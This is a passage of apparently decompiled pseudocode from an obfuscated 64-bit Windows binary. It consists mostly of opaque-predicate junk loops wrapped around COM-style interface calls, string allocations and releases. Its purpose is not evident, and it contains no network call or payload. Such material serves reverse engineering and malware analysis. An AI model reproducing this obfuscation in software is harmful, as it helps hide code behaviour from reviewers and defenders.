                                            uVar9 = 0;
                                            do {
                                              uVar9 = uVar9 + 1;
                                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                          }
                                        }
                                        uVar9 = uVar8 ^ (uint)&local_759 ^ 0x192c453e;
                                        uVar12 = uVar9 + 0xa14da342;
                                        if ((uVar12 + (uVar9 ^ uVar12) * -0x5eb25cbd >> 0xe & 1) !=
                                            0) {
                                          uVar9 = 0;
                                          do {
                                            uVar9 = uVar9 + 1;
                                          } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                        }
                                        if (((uVar8 ^ (uint)&local_759 ^ 0x4ef32e18) * -0x47ab7c80
                                             >> 0x17 & 1) != 0) {
                                          uVar9 = 0;
                                          do {
                                            uVar9 = uVar9 + 1;
                                          } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                        }
                                        uVar9 = uVar8 ^ (uint)&local_759 ^ 0xdef78069;
                                        uVar12 = uVar9 + 0x9689efde;
                                        if ((uVar12 + (uVar9 ^ uVar12) * -0x69761021 >> 0x14 & 1) !=
                                            0) {
                                          uVar9 = 0;
                                          do {
                                            uVar9 = uVar9 + 1;
                                          } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                        }
                                        local_138[local_748] = 0;
                                        if (((uVar8 ^ (uint)&local_759 ^ 0x4bbfe9ff) * -0x61d12580
                                             >> 0x1b & 1) != 0) {
                                          uVar9 = 0;
                                          do {
                                            uVar9 = uVar9 + 1;
                                          } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                        }
                                        FUN_140002270((longlong)local_58,0x20,(longlong)local_138);
                                        uVar9 = uVar8 ^ (uint)&local_759 ^ 0xaf243208;
                                        uVar12 = uVar9 + 0x6438203b;
                                        if ((uVar12 + (uVar9 ^ uVar12) * 0x6438203b >> 6 & 1) != 0)
                                        {
                                          uVar9 = 0;
                                          do {
                                            uVar9 = uVar9 + 1;
                                          } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                        }
                                        FUN_140002270((longlong)local_58,0x20,0x1400a8d2a);
                                        if ((((uVar8 ^ (uint)&local_759) + 0x99dee9f ^ 0xd785f56c) *
                                             -0x3f206800 >> 0xe & 1) != 0) {
                                          uVar9 = 0;
                                          do {
                                            uVar9 = uVar9 + 1;
                                          } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                        }
                                        uVar9 = uVar8 ^ (uint)&local_759 ^ 0xe73f5e83;
                                        uVar12 = uVar9 + 0xdb3a9dc2;
                                        if ((uVar12 + (uVar9 ^ uVar12) * -0x24c5623d >> 0x1e & 1) !=
                                            0) {
                                          uVar9 = 0;
                                          do {
                                            uVar9 = uVar9 + 1;
                                          } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                        }
                                        local_188 = FUN_14006ade0(DAT_1400ab4f0,local_58);
                                        uVar9 = uVar8 ^ (uint)&local_759 ^ 0xd552a1e4;
                                        uVar12 = uVar9 + 0xf6a0e0df;
                                        if ((uVar12 + (uVar9 ^ uVar12) * -0x95f1f21 >> 0x18 & 1) !=
                                            0) {
                                          uVar9 = 0;
                                          do {
                                            uVar9 = uVar9 + 1;
                                          } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                        }
                                        uVar9 = uVar8 ^ (uint)&local_759 ^ 0xd8d15c35;
                                        uVar12 = uVar9 + 0x6a955118;
                                        if ((uVar12 + (uVar9 ^ uVar12) * 0x6a955119 >> 0xe & 1) != 0
                                           ) {
                                          uVar9 = 0;
                                          do {
                                            uVar9 = uVar9 + 1;
                                          } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                        }
                                        if (local_188 != 0) {
                                          uVar9 = uVar8 ^ (uint)&local_759 ^ 0x80686bae;
                                          uVar12 = uVar9 + 0x9aa4f42f;
                                          if ((uVar12 + (uVar9 ^ uVar12) * -0x655b0bd1 >> 0x11 & 1)
                                              != 0) {
                                            uVar9 = 0;
                                            do {
                                              uVar9 = uVar9 + 1;
                                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                          }
                                          if ((((uVar8 ^ (uint)&local_759) + 0xf9ce8a22 ^ 0x797bb14e
                                               ) * -0x7f4ac493 >> 0x1c & 1) != 0) {
                                            uVar9 = 0;
                                            do {
                                              uVar9 = uVar9 + 1;
                                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                          }
                                          uVar12 = uVar8 ^ (uint)&local_759 ^ 0x55042113;
                                          uVar9 = uVar12 * -0xfcdb441 >> 0xd;
                                          if ((uVar12 * 0x1925df80 >> 0x1e & 1) != 0) {
                                            uVar9 = 0;
                                            do {
                                              uVar9 = uVar9 + 1;
                                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                            uVar9 = uVar8;
                                          }
                                          (**(code **)(*local_200 + 0xa8))
                                                    (local_200,local_188,uVar9);
                                          uVar9 = uVar8 ^ (uint)&local_759 ^ 0x27a2cc5b;
                                          uVar12 = uVar9 + 0x219bffb4;
                                          if ((uVar12 + (uVar9 ^ uVar12) * 0x219bffb5 >> 9 & 1) != 0
                                             ) {
                                            uVar9 = 0;
                                            do {
                                              uVar9 = uVar9 + 1;
                                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                          }
                                          if ((((uVar8 ^ (uint)&local_759) + 0xb0f72556 ^ 0xd4ed3f0f
                                               ) * -0x2f2d3800 >> 0x1e & 1) != 0) {
                                            uVar9 = 0;
                                            do {
                                              uVar9 = uVar9 + 1;
                                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                          }
                                          uVar12 = uVar8 ^ (uint)&local_759 ^ 0xa849fe52;
                                          uVar9 = uVar12 * 0x181b48d5 >> 0xd;
                                          if ((uVar12 * 0xda46a80 >> 0x13 & 1) != 0) {
                                            uVar9 = 0;
                                            do {
                                              uVar9 = uVar9 + 1;
                                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                            uVar9 = uVar8;
                                          }
                                          (*DAT_1400ab508)(local_188,uVar9);
                                        }
                                      }
                                      uVar9 = uVar8 ^ (uint)&local_759 ^ 0x1127310c;
                                      if (((uVar9 * 0x30c4cf80 ^ uVar9 * 0x6a61899f >> 0xd) >> 8 & 1
                                          ) != 0) {
                                        uVar9 = 0;
                                        do {
                                          uVar9 = uVar9 + 1;
                                        } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                      }
                                      FUN_14006b010((longlong *)&local_200);
                                    }
                                  }
                                  uVar9 = uVar8 ^ (uint)&local_759 ^ 0x80c3c362;
                                  uVar12 = uVar9 + 0xd941ca4;
                                  if ((uVar12 + (uVar9 ^ uVar12) * 0xd941ca5 >> 10 & 1) != 0) {
                                    uVar9 = 0;
                                    do {
                                      uVar9 = uVar9 + 1;
                                    } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                  }
                                  FUN_14006b050((longlong *)&local_1d8);
                                  uVar9 = uVar8 ^ (uint)&local_759 ^ 0x2662cdb1;
                                  uVar12 = uVar9 + 0x6d3a31f5;
                                  if ((uVar12 + (uVar9 ^ uVar12) * 0x6d3a31f5 & 1) != 0) {
                                    uVar9 = 0;
                                    do {
                                      uVar9 = uVar9 + 1;
                                    } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                  }
                                  if ((((uVar8 ^ (uint)&local_759) + 0xf771209a ^ 0x3bcc4964) *
                                       -0x33429601 >> 0x1d & 1) != 0) {
                                    uVar9 = 0;
                                    do {
                                      uVar9 = uVar9 + 1;
                                    } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                  }
                                  uVar9 = uVar8 ^ (uint)&local_759 ^ 0xa7236cd2;
                                  uVar12 = uVar9 + 0x7d0c4670;
                                  if ((uVar12 + (uVar9 ^ uVar12) * 0x7d0c4671 >> 0xd & 1) != 0) {
                                    uVar9 = 0;
                                    do {
                                      uVar9 = uVar9 + 1;
                                    } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                  }
                                  local_754 = (**(code **)(*local_240 + 0x88))(local_240,&local_1e0)
                                  ;
                                  if (((uVar8 ^ (uint)&local_759 ^ 0xf74b7d44) * -0x513b1eed >> 0x10
                                      & 1) != 0) {
                                    uVar9 = 0;
                                    do {
                                      uVar9 = uVar9 + 1;
                                    } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                  }
                                  uVar9 = uVar8 ^ (uint)&local_759 ^ 0xa4317923;
                                  uVar12 = uVar9 + 0xc0bcccd3;
                                  if ((uVar12 + (uVar9 ^ uVar12) * -0x3f43332d >> 0x18 & 1) != 0) {
                                    uVar9 = 0;
                                    do {
                                      uVar9 = uVar9 + 1;
                                    } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                  }
                                  if (((uVar8 ^ (uint)&local_759 ^ 0x99a008cc) * -0x5f220180 >> 0x1a
                                      & 1) != 0) {
                                    uVar9 = 0;
                                    do {
                                      uVar9 = uVar9 + 1;
                                    } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                  }
                                  if (-1 < local_754) {
                                    uVar9 = uVar8 ^ (uint)&local_759 ^ 0xe443f7ec;
                                    if (((uVar9 * 0x29844380 ^ uVar9 * 0x74530887 >> 0xd) >> 9 & 1)
                                        != 0) {
                                      uVar9 = 0;
                                      do {
                                        uVar9 = uVar9 + 1;
                                      } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                    }
                                    if (local_1e0 != (longlong *)0x0) {
                                      if ((((uVar8 ^ (uint)&local_759) + 0x1aeadd05 ^ 0x7b52dd7a) *
                                           0x61b8007f >> 0x1e & 1) != 0) {
                                        uVar9 = 0;
                                        do {
                                          uVar9 = uVar9 + 1;
                                        } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                      }
                                      local_754 = (**(code **)(*local_1e0 + 0x60))
                                                            (local_1e0,0,&local_1e8);
                                      uVar9 = uVar8 ^ (uint)&local_759 ^ 0x1f65570c;
                                      uVar12 = uVar9 + 0xd6ef680d;
                                      if ((uVar12 + (uVar9 ^ uVar12) * -0x291097f3 >> 0x1a & 1) != 0
                                         ) {
                                        uVar9 = 0;
                                        do {
                                          uVar9 = uVar9 + 1;
                                        } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                      }
                                      if ((((uVar8 ^ (uint)&local_759) + 0x44bd821e ^ 0x3461cf98) *
                                           -0x1d93c800 >> 0x10 & 1) != 0) {
                                        uVar9 = 0;
                                        do {
                                          uVar9 = uVar9 + 1;
                                        } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                      }
                                      uVar9 = uVar8 ^ (uint)&local_759 ^ 0xf945df23;
                                      uVar12 = uVar9 + 0x3f179b2;
                                      if ((uVar12 + (uVar9 ^ uVar12) * 0x3f179b3 >> 3 & 1) != 0) {
                                        uVar9 = 0;
                                        do {
                                          uVar9 = uVar9 + 1;
                                        } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                      }
                                      FUN_14006b090((longlong *)&local_1e0);
                                      if ((((uVar8 ^ (uint)&local_759) + 0xa283e26b ^ 0x37d625e7) *
                                           -0x51c39800 >> 0x16 & 1) != 0) {
                                        uVar9 = 0;
                                        do {
                                          uVar9 = uVar9 + 1;
                                        } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                      }
                                      uVar9 = uVar8 ^ (uint)&local_759 ^ 0x222ef24;
                                      uVar12 = uVar9 + 0xf5e13d2f;
                                      if ((uVar12 + (uVar9 ^ uVar12) * -0xa1ec2d1 >> 0x18 & 1) != 0)
                                      {
                                        uVar9 = 0;
                                        do {
                                          uVar9 = uVar9 + 1;
                                        } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                      }
                                      uVar9 = uVar8 ^ (uint)&local_759 ^ 0x5c841d73;
                                      if (((uVar9 * 0x6cadbb80 ^ uVar9 * 0x22d95b77 >> 0xd) >> 10 &
                                          1) != 0) {
                                        uVar9 = 0;
                                        do {
                                          uVar9 = uVar9 + 1;
                                        } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                      }
                                      if ((local_754 < 0) || (local_1e8 == (undefined8 *)0x0)) {
                                        if (((uVar8 ^ (uint)&local_759 ^ 0x4c959d90) * -0x26a1c780
                                             >> 0x19 & 1) != 0) {
                                          uVar9 = 0;
                                          do {
                                            uVar9 = uVar9 + 1;
                                          } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                        }
                                      }
                                      else {
                                        if ((((uVar8 ^ (uint)&local_759) + 0xe170eda9 ^ 0x6d24df9c)
                                             * -0x5e6e5800 >> 0x18 & 1) != 0) {
                                          uVar9 = 0;
                                          do {
                                            uVar9 = uVar9 + 1;
                                          } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                        }
                                        if ((((uVar8 ^ (uint)&local_759) + 0x520b8e0b ^ 0x3805461b)
                                             * 0x76408800 >> 0x14 & 1) != 0) {
                                          uVar9 = 0;
                                          do {
                                            uVar9 = uVar9 + 1;
                                          } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                        }
                                        if ((((uVar8 ^ (uint)&local_759) + 0x52d935df ^ 0x7f1d19d3)
                                             * 0x21606800 >> 0x16 & 1) != 0) {
                                          uVar9 = 0;
                                          do {
                                            uVar9 = uVar9 + 1;
                                          } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                        }
                                        local_754 = (**(code **)*local_1e8)
                                                              (local_1e8,&DAT_1400a7034,&local_1f0);
                                        if ((((uVar8 ^ (uint)&local_759) + 0x48f94ad9 ^ 0xdf9775fd)
                                             * 0x71f92800 >> 0x19 & 1) != 0) {
                                          uVar9 = 0;
                                          do {
                                            uVar9 = uVar9 + 1;
                                          } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                        }
                                        uVar9 = uVar8 ^ (uint)&local_759 ^ 0xe23589d7;
                                        uVar12 = uVar9 + 0x282e71e8;
                                        if ((uVar12 + (uVar9 ^ uVar12) * 0x282e71e9 >> 0x11 & 1) !=
                                            0) {
                                          uVar9 = 0;
                                          do {
                                            uVar9 = uVar9 + 1;
                                          } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                        }
                                        if ((local_754 < 0) || (local_1f0 == (longlong *)0x0)) {
                                          uVar9 = uVar8 ^ (uint)&local_759 ^ 0xb28b025b;
                                          uVar12 = uVar9 + 0xc37d3248;
                                          if ((uVar12 + (uVar9 ^ uVar12) * -0x3c82cdb7 >> 0x15 & 1)
                                              != 0) {
                                            uVar9 = 0;
                                            do {
                                              uVar9 = uVar9 + 1;
                                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                          }
                                        }
                                        else {
                                          if ((((uVar8 ^ (uint)&local_759) + 0xbc9b8b57 ^ 0xb92637a9
                                               ) * -0x12180800 >> 0x1d & 1) != 0) {
                                            uVar9 = 0;
                                            do {
                                              uVar9 = uVar9 + 1;
                                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                          }
                                          uVar9 = uVar8 ^ (uint)&local_759 ^ 0x36c3bebc;
                                          uVar12 = uVar9 + 0x9c2d727c;
                                          if ((uVar12 + (uVar9 ^ uVar12) * -0x63d28d83 >> 0x1d & 1)
                                              != 0) {
                                            uVar9 = 0;
                                            do {
                                              uVar9 = uVar9 + 1;
                                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                          }
                                          local_190 = FUN_14006ade0(DAT_1400ab4f0,local_160);
                                          if ((((uVar8 ^ (uint)&local_759) + 0x6a23e66c ^ 0x321efd51
                                               ) * -0x17261800 >> 0x13 & 1) != 0) {
                                            uVar9 = 0;
                                            do {
                                              uVar9 = uVar9 + 1;
                                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                          }
                                          uVar9 = uVar8 ^ (uint)&local_759 ^ 0xdf579b97;
                                          uVar12 = uVar9 + 0xf52e3cd1;
                                          if ((uVar12 + (uVar9 ^ uVar12) * -0xad1c32f >> 0x16 & 1)
                                              != 0) {
                                            uVar9 = 0;
                                            do {
                                              uVar9 = uVar9 + 1;
                                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                          }
                                          if (((uVar8 ^ (uint)&local_759 ^ 0x4c2d244) * 0x24f38980
                                               >> 0x1d & 1) != 0) {
                                            uVar9 = 0;
                                            do {
                                              uVar9 = uVar9 + 1;
                                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                          }
                                          if ((int)(((uVar8 ^ (uint)&local_759) + 0xed31283 ^
                                                    0x34f971e9) * 0x3a2a636b) < 0) {
                                            uVar9 = 0;
                                            do {
                                              uVar9 = uVar9 + 1;
                                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                          }
                                          if (((uVar8 ^ (uint)&local_759 ^ 0x4924128c) * 0x2d5dc480
                                               >> 0x16 & 1) != 0) {
                                            uVar9 = 0;
                                            do {
                                              uVar9 = uVar9 + 1;
                                            } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                          }
                                          if (local_190 == 0) {
                                            if (((uVar8 ^ (uint)&local_759 ^ 0xbabfe286) *
                                                 0x5b57ee03 >> 0xe & 1) != 0) {
                                              uVar9 = 0;
                                              do {
                                                uVar9 = uVar9 + 1;
                                              } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                            }
                                            uVar9 = uVar8 ^ (uint)&local_759 ^ 0xdca5181e;
                                            uVar12 = uVar9 + 0x917fc4d7;
                                            if ((uVar12 + (uVar9 ^ uVar12) * -0x6e803b29 >> 0xb & 1)
                                                != 0) {
                                              uVar9 = 0;
                                              do {
                                                uVar9 = uVar9 + 1;
                                              } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                            }
                                            local_754 = -0x7ff8fff2;
                                          }
                                          else {
                                            uVar9 = uVar8 ^ (uint)&local_759 ^ 0xb425ce9f;
                                            if (((uVar9 * 0x1d283980 ^ uVar9 * -0x3dc5af8d >> 0xd)
                                                 >> 0xd & 1) != 0) {
                                              uVar9 = 0;
                                              do {
                                                uVar9 = uVar9 + 1;
                                              } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                            }
                                            if (((uVar8 ^ (uint)&local_759 ^ 0x9ad8ef78) *
                                                 0x48aa0503 >> 0x12 & 1) != 0) {
                                              uVar9 = 0;
                                              do {
                                                uVar9 = uVar9 + 1;
                                              } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                            }
                                            if ((((uVar8 ^ (uint)&local_759) + 0x5b2e860a ^
                                                 0x97443889) * 0x55f41800 >> 0x11 & 1) != 0) {
                                              uVar9 = 0;
                                              do {
                                                uVar9 = uVar9 + 1;
                                              } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                            }
                                            local_754 = (**(code **)(*local_1f0 + 0x58))
                                                                  (local_1f0,local_190);
                                            if ((((uVar8 ^ (uint)&local_759) + 0xeb6adb29 ^
                                                 0x4db104f0) * -0x21013800 >> 0x10 & 1) != 0) {
                                              uVar9 = 0;
                                              do {
                                                uVar9 = uVar9 + 1;
                                              } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                            }
                                            uVar9 = 0;
                                            if ((int)(((uVar8 ^ (uint)&local_759) + 0x9c96503c ^
                                                      0xaac9fcf4) * 0x365facc9) < 0) {
                                              uVar9 = 0;
                                              do {
                                                uVar9 = uVar9 + 1;
                                              } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                            }
                                            if ((((uVar8 ^ (uint)&local_759) + 0x6875348d ^
                                                 0x30436b5e) * 0x58365fd3 >> 0x1a & 1) != 0) {
                                              uVar12 = 0;
                                              do {
                                                uVar12 = uVar12 + 1;
                                                uVar9 = uVar8;
                                              } while (uVar12 < ((uint)&local_759 & 3) + 1);
                                            }
                                            uVar12 = uVar8 ^ (uint)&local_759 ^ 0xfa558106;
                                            if (((uVar12 * -0x1324a080 ^ uVar12 * -0x70264941 >> 0xd
                                                 ) >> 10 & 1) != 0) {
                                              uVar12 = 0;
                                              do {
                                                uVar12 = uVar12 + 1;
                                                uVar9 = uVar8;
                                              } while (uVar12 < ((uint)&local_759 & 3) + 1);
                                            }
                                            (*DAT_1400ab508)(local_190,uVar9);
                                            uVar9 = uVar8 ^ (uint)&local_759 ^ 0xf5e03f19;
                                            uVar12 = uVar9 + 0x1bd48c61;
                                            if ((uVar12 + (uVar9 ^ uVar12) * 0x1bd48c61 >> 0x1c & 1)
                                                != 0) {
                                              uVar9 = 0;
                                              do {
                                                uVar9 = uVar9 + 1;
                                              } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                            }
                                            uVar9 = uVar8 ^ (uint)&local_759 ^ 0xc19230b6;
                                            uVar12 = uVar9 + 0x3c5730db;
                                            if ((uVar12 + (uVar9 ^ uVar12) * 0x3c5730db >> 10 & 1)
                                                != 0) {
                                              uVar9 = 0;
                                              do {
                                                uVar9 = uVar9 + 1;
                                              } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                            }
                                            if (((uVar8 ^ (uint)&local_759 ^ 0xbccc031e) * 0x28ee880
                                                 >> 0x1e & 1) != 0) {
                                              uVar9 = 0;
                                              do {
                                                uVar9 = uVar9 + 1;
                                              } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                            }
                                            if (-1 < local_754) {
                                              if ((((uVar8 ^ (uint)&local_759) + 0xa0e6754c ^
                                                   0xcdaa3155) * 0x6220c800 >> 0xc & 1) != 0) {
                                                uVar9 = 0;
                                                do {
                                                  uVar9 = uVar9 + 1;
                                                } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                              }
                                              FUN_14006b0d0((longlong *)&local_1f0);
                                              uVar9 = uVar8 ^ (uint)&local_759 ^ 0xb14370db;
                                              uVar12 = uVar9 + 0x866a7707;
                                              if ((uVar12 + (uVar9 ^ uVar12) * -0x799588f9 >> 7 & 1)
                                                  != 0) {
                                                uVar9 = 0;
                                                do {
                                                  uVar9 = uVar9 + 1;
                                                } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                              }
                                              FUN_14006b110((longlong *)&local_1e8);
                                              uVar9 = uVar8 ^ (uint)&local_759 ^ 0xbffd94;
                                              uVar12 = uVar9 + 0xe9b94826;
                                              if ((uVar12 + (uVar9 ^ uVar12) * -0x1646b7d9 >> 0xe &
                                                  1) != 0) {
                                                uVar9 = 0;
                                                do {
                                                  uVar9 = uVar9 + 1;
                                                } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                              }
                                              if ((((uVar8 ^ (uint)&local_759) + 0x76ae3ab8 ^
                                                   0xd235e8f5) * -0x216d9800 >> 0x1a & 1) != 0) {
                                                uVar9 = 0;
                                                do {
                                                  uVar9 = uVar9 + 1;
                                                } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                              }
                                              if ((((uVar8 ^ (uint)&local_759) + 0xb6cac2af ^
                                                   0xd309a182) * 0x1b196800 >> 0x12 & 1) != 0) {
                                                uVar9 = 0;
                                                do {
                                                  uVar9 = uVar9 + 1;
                                                } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                              }
                                              uVar9 = uVar8 ^ (uint)&local_759 ^ 0xfa777b5c;
                                              uVar12 = uVar9 + 0xa900487a;
                                              if ((uVar12 + (uVar9 ^ uVar12) * -0x56ffb785 >> 0xd &
                                                  1) != 0) {
                                                uVar9 = 0;
                                                do {
                                                  uVar9 = uVar9 + 1;
                                                } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                              }
                                              if ((((uVar8 ^ (uint)&local_759) + 0xaeed4df2 ^
                                                   0x528bff0c) * 0x3597f800 >> 0x10 & 1) != 0) {
                                                uVar9 = 0;
                                                do {
                                                  uVar9 = uVar9 + 1;
                                                } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                              }
                                              local_1a8 = FUN_14006ade0(DAT_1400ab4f0,local_158);
                                              if ((((uVar8 ^ (uint)&local_759) + 0x3f3f8156 ^
                                                   0x32ccfb2c) * -0x642c2800 >> 0x19 & 1) != 0) {
                                                uVar9 = 0;
                                                do {
                                                  uVar9 = uVar9 + 1;
                                                } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                              }
                                              if ((((uVar8 ^ (uint)&local_759) + 0xa8383fd8 ^
                                                   0xcc16c17e) * 0x77f53800 >> 0x15 & 1) != 0) {
                                                uVar9 = 0;
                                                do {
                                                  uVar9 = uVar9 + 1;
                                                } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                              }
                                              if (local_1a8 == 0) {
                                                if ((((uVar8 ^ (uint)&local_759) + 0x491c9043 ^
                                                     0x5ac55028) * 0x13d9c06b >> 0x1d & 1) != 0) {
                                                  uVar9 = 0;
                                                  do {
                                                    uVar9 = uVar9 + 1;
                                                  } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                                }
                                                local_754 = -0x7ff8fff2;
                                              }
                                              else {
                                                uVar9 = uVar8 ^ (uint)&local_759 ^ 0x222f15bd;
                                                uVar12 = uVar9 + 0xce1917f1;
                                                if ((uVar12 + (uVar9 ^ uVar12) * -0x31e6e80f >> 0x1a
                                                    & 1) != 0) {
                                                  uVar9 = 0;
                                                  do {
                                                    uVar9 = uVar9 + 1;
                                                  } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                                }
                                                uVar9 = uVar8 ^ (uint)&local_759 ^ 0x99f69b96;
                                                uVar12 = uVar9 + 0xedd21719;
                                                if ((uVar12 + (uVar9 ^ uVar12) * -0x122de8e7 >> 0x13
                                                    & 1) != 0) {
                                                  uVar9 = 0;
                                                  do {
                                                    uVar9 = uVar9 + 1;
                                                  } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                                }
                                                uVar9 = uVar8 ^ (uint)&local_759 ^ 0x85966bbb;
                                                if (((uVar9 * 0x7a31b80 ^ uVar9 * -0x47f0b9c9 >> 0xd
                                                     ) >> 10 & 1) != 0) {
                                                  uVar9 = 0;
                                                  do {
                                                    uVar9 = uVar9 + 1;
                                                  } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                                }
                                                uVar9 = uVar8 ^ (uint)&local_759 ^ 0xc61d968d;
                                                if (((uVar9 * 0x64fcae80 ^
                                                     uVar9 * -0x593606a3 >> 0xd) >> 8 & 1) != 0) {
                                                  uVar9 = 0;
                                                  do {
                                                    uVar9 = uVar9 + 1;
                                                  } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                                }
                                                (**(code **)(*local_210 + 0x78))
                                                          (local_210,local_1a8,0);
                                                local_e8 = local_228;
                                                local_e0 = local_220;
                                                local_d8 = local_218;
                                                local_100 = local_228;
                                                local_f8 = local_220;
                                                local_f0 = local_218;
                                                local_118 = local_228;
                                                local_110 = local_220;
                                                local_108 = local_218;
                                                uVar9 = uVar8 ^ (uint)&local_759 ^ 0x3053b2e;
                                                uVar12 = uVar9 + 0x17126eb4;
                                                if ((uVar12 + (uVar9 ^ uVar12) * 0x17126eb5 >> 1 & 1
                                                    ) != 0) {
                                                  uVar9 = 0;
                                                  do {
                                                    uVar9 = uVar9 + 1;
                                                  } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                                }
                                                local_754 = (**(code **)(*local_210 + 0x88))
                                                                      (local_210,local_1a8,local_240
                                                                       ,6,&local_118,&local_100,3,
                                                                       &local_e8,&local_198);
                                                if (((uVar8 ^ (uint)&local_759 ^ 0xa922bbc4) *
                                                     -0x52985980 >> 0x14 & 1) != 0) {
                                                  uVar9 = 0;
                                                  do {
                                                    uVar9 = uVar9 + 1;
                                                  } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                                }
                                                if (((uVar8 ^ (uint)&local_759 ^ 0xdbb3abf1) *
                                                     -0x18e36e79 >> 0xd & 1) != 0) {
                                                  uVar9 = 0;
                                                  do {
                                                    uVar9 = uVar9 + 1;
                                                  } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                                }
                                                uVar9 = uVar8 ^ (uint)&local_759 ^ 0x57e01989;
                                                if (((uVar9 * -0x184b2580 ^
                                                     uVar9 * -0x1430964b >> 0xd) >> 0xf & 1) != 0) {
                                                  uVar9 = 0;
                                                  do {
                                                    uVar9 = uVar9 + 1;
                                                  } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                                }
                                                uVar12 = (uVar8 ^ (uint)&local_759) + 0x42e6d7a ^
                                                         0x654bf106;
                                                uVar9 = uVar12 * 0x61659c7d >> 0x15;
                                                if ((uVar12 * 0x2ce3e800 >> 0x1e & 1) != 0) {
                                                  uVar9 = 0;
                                                  do {
                                                    uVar9 = uVar9 + 1;
                                                  } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                                  uVar9 = uVar8;
                                                }
                                                (*DAT_1400ab508)(local_1a8,uVar9);
                                                if (-1 < local_754) {
                                                  uVar9 = uVar8 ^ (uint)&local_759 ^ 0xb02986d0;
                                                  uVar12 = uVar9 + 0x13ecfea3;
                                                  if ((uVar12 + (uVar9 ^ uVar12) * 0x13ecfea3 >> 4 &
                                                      1) != 0) {
                                                    uVar9 = 0;
                                                    do {
                                                      uVar9 = uVar9 + 1;
                                                    } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                                  }
                                                  if (local_198 != 0) {
                                                    if ((((uVar8 ^ (uint)&local_759) - 0x428579 ^
                                                         0x6677a255) * 0x56c69800 >> 0xc & 1) != 0)
                                                    {
                                                      uVar9 = 0;
                                                      do {
                                                        uVar9 = uVar9 + 1;
                                                      } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                                    }
                                                    FUN_14006b150(&local_198);
                                                    goto LAB_14006a70d;
                                                  }
                                                }
                                                uVar9 = uVar8 ^ (uint)&local_759 ^ 0x7148aaa2;
                                                if (((uVar9 * -0x4e0cb80 ^
                                                     uVar9 * -0x5009c197 >> 0xd) >> 8 & 1) != 0) {
                                                  uVar9 = 0;
                                                  do {
                                                    uVar9 = uVar9 + 1;
                                                  } while (uVar9 < ((uint)&local_759 & 3) + 1);
                                                }
                                                uVar9 = uVar8 ^ (uint)&local_759 ^ 0x6c0b63ea;
                                                uVar12 = uVar9 + 0x316656ae;
                                                if ((uVar12 + (uVar9 ^ uVar12) * 0x316656af >> 5 & 1
                                                    ) != 0) {
                                                  uVar9 = 0;
                                                  do {
                                                    uVar9 = uVar9 + 1;
